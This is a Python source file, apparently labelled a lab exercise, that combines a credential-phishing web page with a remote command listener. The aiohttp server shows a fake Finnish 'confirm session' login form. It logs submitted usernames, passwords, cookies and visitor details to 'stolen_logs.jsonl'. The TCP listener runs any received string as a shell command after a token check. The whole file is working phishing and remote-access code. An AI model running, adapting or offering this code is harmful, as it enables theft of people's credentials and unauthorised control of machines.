"""TrueRAT — laboratorioharjoitus: HTTP-syötti ja pituusprefiksillä kehystetty komentokuuntelija."""

import asyncio
import json
import os
import secrets
import socket
import struct
import subprocess
import sys
import threading
import time
from datetime import datetime, timezone
from pathlib import Path

from aiohttp import web

PHISH_PORT = int(os.environ.get("PHISH_PORT", "8080"))
RAT_PORT = int(os.environ.get("RAT_PORT", "9090"))
PHISH_BIND = os.environ.get("PHISH_BIND", "127.0.0.1")
RAT_BIND = os.environ.get("RAT_BIND", "127.0.0.1")
LOG_PATH = Path(os.environ.get("LOG_FILE", "stolen_logs.jsonl"))
MAX_LOG_BYTES = int(os.environ.get("MAX_LOG_BYTES", str(5 * 1024 * 1024)))
COMMAND_TIMEOUT = float(os.environ.get("COMMAND_TIMEOUT", "60"))

TRUST_PROXY = os.environ.get("TRUST_PROXY") == "1"
MAX_FRAME = 64 * 1024
MAX_OUTPUT = 1024 * 1024
FRAME_HEADER = struct.Struct("!I")

PAGE = """<!doctype html>
<html lang="fi">
<head><meta charset="utf-8"><title>Vahvista istunto</title>
<style>
 body { background:#f0f0f0; display:flex; justify-content:center; align-items:center;
        height:100vh; margin:0; font-family:system-ui,sans-serif; }
 .box { background:#fff; padding:28px 32px; border-radius:12px;
        box-shadow:0 2px 12px #0002; width:320px; }
 h2 { margin:0 0 6px; font-size:18px; }
 p { color:#555; font-size:13px; margin:0; }
 label { display:block; font-size:12px; color:#555; margin:14px 0 4px; }
 input { width:100%; box-sizing:border-box; padding:9px; border:1px solid #ccc;
         border-radius:6px; font-size:14px; }
 button { width:100%; margin-top:18px; padding:10px; border:0; border-radius:6px;
          background:#1a73e8; color:#fff; font-size:14px; cursor:pointer; }
</style></head>
<body><div class="box">
  <h2>Vahvista istunto</h2>
  <p>Yhteys katkesi. Kirjaudu sisään jatkaaksesi.</p>
  <form method="post" action="/">
    <label for="u">Sähköposti</label>
    <input id="u" name="username" autocomplete="username">
    <label for="p">Salasana</label>
    <input id="p" name="password" type="password" autocomplete="current-password">
    <button type="submit">Jatka</button>
  </form>
</div></body></html>"""

DONE_PAGE = """<!doctype html>
<html lang="fi"><head><meta charset="utf-8"><title>Valmis</title></head>
<body style="font-family:sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0">
  <p>Istunto vahvistettu.</p>
</body></html>"""

_log_lock = threading.Lock()


def log_event(record: dict) -> None:
    line = json.dumps(record, ensure_ascii=False)
    with _log_lock:
        if LOG_PATH.exists() and LOG_PATH.stat().st_size >= MAX_LOG_BYTES:
            LOG_PATH.replace(LOG_PATH.with_name(LOG_PATH.name + ".1"))
        with LOG_PATH.open("a", encoding="utf-8") as fh:
            fh.write(line + "\n")


def client_ip(request: web.Request) -> str:
    if TRUST_PROXY:
        forwarded = request.headers.get("X-Forwarded-For", "")
        if forwarded:
            return forwarded.split(",")[0].strip()
    return request.remote or "-"


def base_record(request: web.Request, event: str) -> dict:
    return {
        "ts": datetime.now(timezone.utc).isoformat(timespec="seconds"),
        "event": event,
        "ip": client_ip(request),
        "path": request.path_qs,
        "ua": request.headers.get("User-Agent", ""),
        "referer": request.headers.get("Referer", ""),
    }


async def handle_get(request: web.Request) -> web.Response:
    log_event(base_record(request, "visit"))
    return web.Response(text=PAGE, content_type="text/html")


async def handle_post(request: web.Request) -> web.Response:
    form = await request.post()
    record = base_record(request, "submit")
    record.update(
        username=form.get("username"),
        password=form.get("password"),
        cookies=request.headers.get("Cookie", ""),
    )
    log_event(record)
    print(f"[!] Lomake vastaanotettu: {record['ip']} ({record['username']})")
    return web.Response(text=DONE_PAGE, content_type="text/html")


async def serve_phishing() -> None:
    app = web.Application()
    app.router.add_get("/", handle_get)
    app.router.add_post("/", handle_post)
    app.router.add_get("/favicon.ico", lambda _: web.Response(status=204))

    runner = web.AppRunner(app)
    await runner.setup()
    await web.TCPSite(runner, PHISH_BIND, PHISH_PORT).start()
    print(f"[+] HTTP-kuuntelija {PHISH_BIND}:{PHISH_PORT}")
    await asyncio.Event().wait()


def recv_exact(conn: socket.socket, size: int) -> bytes | None:
    buf = bytearray()
    while len(buf) < size:
        chunk = conn.recv(size - len(buf))
        if not chunk:
            return None
        buf.extend(chunk)
    return bytes(buf)


def recv_frame(conn: socket.socket) -> bytes | None:
    header = recv_exact(conn, FRAME_HEADER.size)
    if header is None:
        return None
    (size,) = FRAME_HEADER.unpack(header)
    if size > MAX_FRAME:
        raise ValueError(f"liian suuri kehys: {size}")
    return recv_exact(conn, size)


def send_frame(conn: socket.socket, payload: bytes) -> None:
    conn.sendall(FRAME_HEADER.pack(len(payload)) + payload)


def run_command(command: str) -> bytes:
    try:
        proc = subprocess.run(
            command, shell=True, capture_output=True, timeout=COMMAND_TIMEOUT
        )
    except subprocess.TimeoutExpired:
        return f"[aikakatkaisu {COMMAND_TIMEOUT:g} s]\n".encode()
    output = proc.stdout + proc.stderr
    if len(output) > MAX_OUTPUT:
        output = output[:MAX_OUTPUT] + b"\n[... leikattu]\n"
    return output + f"[paluukoodi {proc.returncode}]\n".encode()


def handle_connection(conn: socket.socket, addr: tuple, token: str) -> None:
    peer = f"{addr[0]}:{addr[1]}"
    print(f"[!] Yhteys: {peer}")
    conn.settimeout(COMMAND_TIMEOUT + 30)
    try:
        hello = recv_frame(conn)
        if hello is None:
            return
        if not secrets.compare_digest(hello, token.encode()):
            send_frame(conn, b"unauthorized\n")
            print(f"[-] Hylätty: {peer} (väärä token)")
            return
        send_frame(conn, b"ok\n")
        while True:
            frame = recv_frame(conn)
            if frame is None:
                break
            command = frame.decode("utf-8", "replace").strip()
            if command in {"exit", "quit"}:
                break
            if not command:
                send_frame(conn, b"")
                continue
            print(f"[>] {peer}: {command}")
            send_frame(conn, run_command(command))
    except (OSError, ValueError) as exc:
        print(f"[-] Yhteysvirhe {peer}: {exc}")
    finally:
        conn.close()
        print(f"[-] Suljettu: {peer}")


class RatListener:
    def __init__(self, host: str, port: int, token: str):
        self.host = host
        self.port = port
        self.token = token
        self._sock: socket.socket | None = None

    def start(self) -> None:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            sock.bind((self.host, self.port))
            sock.listen(16)
        except OSError:
            sock.close()
            raise
        self._sock = sock
        threading.Thread(target=self._accept_loop, daemon=True).start()
        print(f"[+] TCP-kuuntelija {self.host}:{self.port}")

    def _accept_loop(self) -> None:
        while True:
            sock = self._sock
            if sock is None:
                break
            try:
                conn, addr = sock.accept()
            except OSError:
                if self._sock is None:
                    break
                time.sleep(0.05)
                continue
            threading.Thread(
                target=handle_connection, args=(conn, addr, self.token), daemon=True
            ).start()

    def close(self) -> None:
        if self._sock is not None:
            self._sock.close()
            self._sock = None


def main() -> int:
    sys.stdout.reconfigure(line_buffering=True)
    token = os.environ.get("RAT_TOKEN")
    if not token:
        token = secrets.token_urlsafe(16)
        print(f"[i] RAT_TOKEN puuttui, generoitu: {token}")

    listener = RatListener(RAT_BIND, RAT_PORT, token)
    try:
        listener.start()
        asyncio.run(serve_phishing())
    except KeyboardInterrupt:
        print("\n[+] Sammutetaan")
    except OSError as exc:
        print(f"[-] Käynnistys epäonnistui: {exc}", file=sys.stderr)
        return 1
    finally:
        listener.close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
